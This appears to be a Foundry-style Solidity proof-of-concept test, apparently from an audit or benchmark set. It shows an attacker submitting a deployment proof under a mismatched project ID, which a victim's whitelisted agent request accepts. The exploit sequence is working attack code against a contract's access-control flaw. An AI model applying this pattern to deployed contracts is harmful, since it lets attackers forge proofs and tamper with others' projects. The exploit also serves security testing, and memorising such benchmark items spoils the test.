// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_23_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC4);
        address victim = address(0xB0B);
        _attacker(attacker);
        _victim(victim);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);
        blueprint.addWhitelistAddress(victim);

        bytes32 projectA = bytes32(uint256(1));
        bytes32 projectB = bytes32(uint256(2));

        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(projectB, "rec", "url");

        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithWhitelistUsers(
            projectA, "proposal", attacker, "url", 1
        );

        vm.prank(attacker);
        blueprint.submitProofOfDeployment(projectB, requestID, "proof");

        assertEq(blueprint.getDeploymentProof(requestID), "proof", "proof not stored");
    }
}
